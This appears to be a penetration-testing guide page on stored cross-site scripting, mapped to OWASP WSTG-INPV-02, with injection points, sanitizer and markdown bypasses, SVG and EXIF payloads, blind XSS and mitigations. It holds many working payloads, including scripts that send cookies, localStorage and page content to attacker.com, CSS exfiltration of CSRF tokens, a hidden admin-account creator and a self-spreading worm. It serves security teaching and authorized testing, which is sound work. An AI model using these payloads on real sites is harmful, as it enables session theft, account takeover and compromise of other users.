# Stored Cross-Site Scripting (XSS)

> **OWASP Mapping:** WSTG-INPV-02 — Testing for Stored Cross-Site Scripting
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-79
> **Detection Risk:** Medium
> **Impact Risk:** High

---

## Strategic Overview

Stored XSS (also called persistent XSS) occurs when malicious input is saved by the application — in a database, file system, log, or message queue — and later rendered to other users without proper sanitization. Unlike reflected XSS, the attacker does not need to trick victims into clicking a crafted link. Anyone who views the page containing the stored payload is affected, making this variant significantly more dangerous.

The impact multiplier is substantial: a single stored XSS payload in a popular forum post, user profile, or product review can compromise every user who views it. In multi-tenant applications, stored XSS can lead to cross-tenant data theft. Admin panel stored XSS is particularly valuable because it can escalate to full application takeover if an administrator views the poisoned content.

## Technical Deep-Dive

### Common Injection Points

Stored XSS can exist anywhere user input is persisted and later displayed:

| Injection Point | Display Context | Notes |
|---|---|---|
| Comment/forum posts | Public pages | Most common vector |
| User profiles (display name, bio) | Profile pages, admin panels | Often overlooked |
| File names | File listing pages | Rarely sanitized |
| Email subjects/bodies | Webmail interfaces | HTML rendering |
| Chat messages | Real-time messaging | WebSocket delivery |
| Support tickets | Admin/agent dashboards | Second-order XSS |
| Product reviews | Product pages | Wide audience |
| Address fields | Order management | Admin panel rendering |
| Metadata (EXIF, ID3) | Media galleries | Exotic vector |
| Log entries | Admin log viewers | Log injection |

### Testing Methodology

1. **Map all input persistence points** — Identify every feature where user input is saved and later displayed
2. **Inject canary strings** — Place unique identifiers in each field (`STORED_XSS_FIELD1`, etc.)
3. **Trace output locations** — Check where the canary appears (same page, other pages, admin panels, emails)
4. **Analyze output context** — Determine encoding applied at each output location
5. **Craft context-appropriate payloads** — Use the same context analysis as reflected XSS

### Rich Text Editor XSS

WYSIWYG editors (TinyMCE, CKEditor, Froala) produce HTML output that must be sanitized server-side. Common bypasses:

```html
<!-- Bypassing tag allowlists -->
<img src=x onerror=alert(1)>

<!-- Abusing allowed style attributes -->
<div style="background:url('javascript:alert(1)')">  <!-- older browsers -->
<div style="width:expression(alert(1))">  <!-- IE only, legacy -->

<!-- Nested tag confusion -->
<a href="javascript:alert(1)">click me</a>

<!-- SVG within allowed HTML -->
<svg><use href="data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><image href='1' onerror='alert(1)'/></svg>#x">

<!-- Math ML injection -->
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>
```

Bypass strategy for rich text sanitizers:

1. Identify which tags and attributes are allowed
2. Test if event handlers are stripped from allowed tags
3. Try nesting disallowed tags inside allowed ones
4. Test if the sanitizer handles malformed HTML gracefully

### File Upload XSS

#### SVG Files

SVG is XML-based and can contain JavaScript:

```xml
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
  <circle cx="50" cy="50" r="50"/>
</svg>
```

More evasive SVG payloads:

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <foreignObject width="100" height="100">
    <body xmlns="http://www.w3.org/1999/xhtml">
      <script>alert(document.domain)</script>
    </body>
  </foreignObject>
</svg>
```

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <a xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="javascript:alert(1)">
    <rect width="100" height="100"/>
  </a>
</svg>
```

#### HTML Files

If the application allows uploading `.html` or `.htm` files and serves them from the same origin:

```html
<html><body><script>
fetch('/api/user/profile', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://attacker.com/exfil', {
    method: 'POST',
    body: JSON.stringify(d)
  }));
</script></body></html>
```

#### EXIF Metadata XSS

Inject XSS into image EXIF data (e.g., Comment or Artist field):

```bash
exiftool -Comment='<img src=x onerror=alert(document.domain)>' image.jpg
exiftool -Artist='"><script>alert(1)</script>' image.jpg
```

If the application displays EXIF metadata without encoding, the payload executes.

### Second-Order XSS

Second-order (or higher-order) XSS occurs when input is stored safely in one context but rendered unsafely in a different context:

- **User registration**: Username containing XSS payload is sanitized on the registration page but rendered raw in the admin user management panel
- **Support tickets**: User-submitted data is encoded in the user-facing portal but raw in the internal agent dashboard
- **Import/export**: Data exported to CSV/Excel and reimported into a different system that renders it as HTML
- **Logs**: Malicious input logged to a file, later viewed through an admin log viewer that renders HTML

Testing approach:

1. Submit payloads in all user-facing inputs
2. Browse admin panels, reports, exports, and internal tools to find unsanitized output
3. Check email notifications triggered by user input
4. Review API responses that might be consumed by other front-end applications

### Markdown XSS

Applications using markdown parsers may be vulnerable:

```markdown
[Click me](javascript:alert(1))

[XSS](javascript:alert(document.domain))

![alt](onerror=alert(1)//")

[a](<javascript:alert(1)>)

[XSS]("onclick="alert(1))
```

Some markdown libraries allow raw HTML:

```markdown
Normal text <img src=x onerror=alert(1)> more text

<details open ontoggle=alert(1)>
<summary>Click</summary>
</details>
```

### Email-Based Stored XSS

Webmail applications that render HTML emails:

```html
<div style="position:absolute;top:0;left:0;width:100%;height:100%"
     onmouseover="alert(document.domain)">
</div>

<!-- CSS-based exfiltration (no JS needed) -->
<style>
input[name=csrf][value^="a"] { background: url(https://attacker.com/leak?v=a); }
input[name=csrf][value^="b"] { background: url(https://attacker.com/leak?v=b); }
</style>
```

### Mutation XSS (mXSS)

Mutation XSS exploits differences between how HTML is parsed during sanitization versus browser DOM construction. The sanitizer sees safe HTML, but the browser's DOM parser reinterprets it into dangerous HTML:

```html
<!-- The backtick causes attribute parsing mutation in some parsers -->
<listing>&lt;img src=1 onerror=alert(1)&gt;</listing>

<!-- DOMPurify bypass examples (historical) -->
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>

<!-- Namespace confusion between HTML and SVG/MathML -->
<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">
```

mXSS testing approach:

1. Identify the sanitization library and version
2. Research known mXSS bypasses for that library
3. Test with malformed HTML that might be reparsed differently
4. Use nested namespace elements (SVG, MathML within HTML)

### Self-XSS Escalation

Self-XSS (where only the attacker can trigger their own payload) can sometimes be escalated:

- **CSRF + Self-XSS**: Use CSRF to force the victim to submit the XSS payload into their own context
- **Login CSRF + Self-XSS**: Log the victim into the attacker's account containing the stored payload
- **Clickjacking + Self-XSS**: Frame the page to trick the victim into pasting the payload

### Burp Suite Workflow

1. **Passive Scanner**: Enable "JavaScript analysis" to detect stored XSS indicators in responses
2. **Active Scanner**: Scan form submissions and API endpoints. Check the "Stored XSS" issue type specifically.
3. **Collaborator**: Use Burp Collaborator payloads for blind stored XSS detection:
   ```html
   <img src=x onerror="fetch('https://COLLABORATOR_DOMAIN/?c='+document.cookie)">
   ```
4. **Search**: After injecting canaries, use Burp's search function across all recorded responses to find where stored input appears
5. **Logger++**: Use the BApp extension to track where injected values appear across browsing sessions

### Impact Demonstration

For stored XSS, demonstrate real-world impact beyond `alert()`:

```javascript
// Account takeover via session hijacking
<script>
fetch('https://attacker.com/steal', {
  method: 'POST',
  body: document.cookie,
  mode: 'no-cors'
});
</script>

// Admin action — create new admin user
<script>
fetch('/admin/users/create', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  credentials: 'include',
  body: JSON.stringify({username:'backdoor', password:'P@ss123!', role:'admin'})
});
</script>

// Worm — self-propagating stored XSS
<script>
fetch('/api/profile', {
  method: 'PUT',
  headers: {'Content-Type': 'application/json'},
  credentials: 'include',
  body: JSON.stringify({bio: '<script>/* same payload here */<\/script>'})
});
</script>
```

### Blind Stored XSS

Blind stored XSS occurs when the payload is stored but the attacker cannot directly observe it triggering. The payload executes in a context the attacker cannot access (admin panel, internal tool, email client).

#### Detection with Out-of-Band Callbacks

Use payloads that phone home when executed:

```html
<!-- Burp Collaborator payload -->
<img src=x onerror="fetch('https://COLLABORATOR_ID.oastify.com/?c='+document.cookie)">

<!-- XSS Hunter payload -->
<script src="https://your-xss-hunter-instance.com/probe.js"></script>

<!-- Custom callback server -->
<img src=x onerror="var i=new Image();i.src='https://attacker.com/blind?url='+encodeURIComponent(location.href)+'&cookie='+encodeURIComponent(document.cookie)+'&dom='+encodeURIComponent(document.body.innerHTML.substring(0,500))">
```

#### Comprehensive Blind XSS Payload

Inject a payload that captures maximum context when it fires:

```javascript
<script>
(function(){
  var data = {
    url: location.href,
    cookie: document.cookie,
    localStorage: JSON.stringify(localStorage),
    dom: document.documentElement.outerHTML.substring(0, 2000),
    origin: location.origin,
    referrer: document.referrer,
    userAgent: navigator.userAgent
  };
  fetch('https://attacker.com/blind-xss', {
    method: 'POST',
    body: JSON.stringify(data),
    mode: 'no-cors',
    headers: {'Content-Type': 'text/plain'}
  });
})();
</script>
```

#### High-Value Blind XSS Targets

| Input Point | Likely Viewer | Impact |
|---|---|---|
| Support ticket content | Support agent | Internal tool access |
| User-Agent header | Admin log viewer | Admin panel compromise |
| Referer header | Analytics dashboard | Marketing tool access |
| Registration fields | Admin user list | Admin panel XSS |
| Feedback/survey forms | Product team tools | Internal network access |
| Order notes | Fulfillment dashboard | E-commerce admin |
| Error reports | Developer tools | Source code/infra access |

### Stored XSS in API Responses

Modern SPAs consume API responses and render them client-side. If the API stores and returns unsanitized data:

```json
GET /api/comments
{
  "comments": [
    {
      "id": 1,
      "author": "attacker",
      "body": "<img src=x onerror=alert(document.domain)>",
      "created": "2025-01-15"
    }
  ]
}
```

If the front-end renders `comment.body` using `innerHTML`, `v-html`, or `dangerouslySetInnerHTML`, the XSS fires. The API itself may appear secure (proper Content-Type, no browser rendering), but the client-side consumer introduces the vulnerability.

Testing approach:

1. Inject XSS payloads via API (POST/PUT requests)
2. Check if the API returns them unencoded (GET requests)
3. Verify whether the front-end renders them unsafely
4. Check if different API consumers (web app, mobile app, admin panel) handle the data differently

### Testing Checklist

```
[ ] Map all user input persistence points
[ ] Inject unique canaries in each field
[ ] Trace canary output in same page, other pages, admin panels, emails
[ ] Test rich text editor sanitization bypass
[ ] Test file upload XSS (SVG, HTML, EXIF)
[ ] Check for second-order XSS in admin/internal contexts
[ ] Test markdown injection if markdown is used
[ ] Deploy blind XSS payloads for admin-only contexts
[ ] Test mutation XSS if client-side sanitization is used
[ ] Verify impact with session hijacking / admin action PoC
[ ] Check API responses for stored unsanitized data
[ ] Test self-XSS escalation via CSRF or clickjacking
```

## Detection & Mitigation Awareness

Mitigations encountered during testing:

- **Server-side HTML sanitization**: Libraries like DOMPurify, Bleach, or built-in framework sanitizers. Check version for known bypasses.
- **Content-Type headers**: Serving uploaded files with `Content-Type: application/octet-stream` or `Content-Disposition: attachment` prevents browser rendering.
- **Separate domain for user content**: Hosting user-uploaded content on a different domain (e.g., `usercontent.example.com`) limits cookie access.
- **CSP**: Strict CSP with nonces blocks inline script execution from stored payloads.
- **Input length limits**: May truncate payloads, requiring shorter alternatives.

Detection indicators:

- HTML tags or JavaScript keywords in database fields
- Unusual content in fields expected to contain plain text
- CSP violation reports from stored content pages
- Anomalous outbound requests from user browsers (exfiltration)

## Cross-References

- [File Upload Attacks](../08-server-side-attacks/file-upload.md) — File upload XSS vectors
- [Reflected XSS](xss-reflected.md) — Non-persistent XSS variant
- [DOM XSS](xss-dom.md) — Client-side XSS variant
- [CSRF](csrf.md) — Combining CSRF with self-XSS for escalation
- [CSP Bypass](csp-bypass.md) — Bypassing CSP that blocks stored XSS execution

## References

- OWASP Testing Guide: Testing for Stored XSS (WSTG-INPV-02)
- PortSwigger Web Security Academy: Stored XSS
- CWE-79: Improper Neutralization of Input During Web Page Generation
- DOMPurify Bypass Research: Cure53 publications
- Mutation XSS research by Mario Heiderich
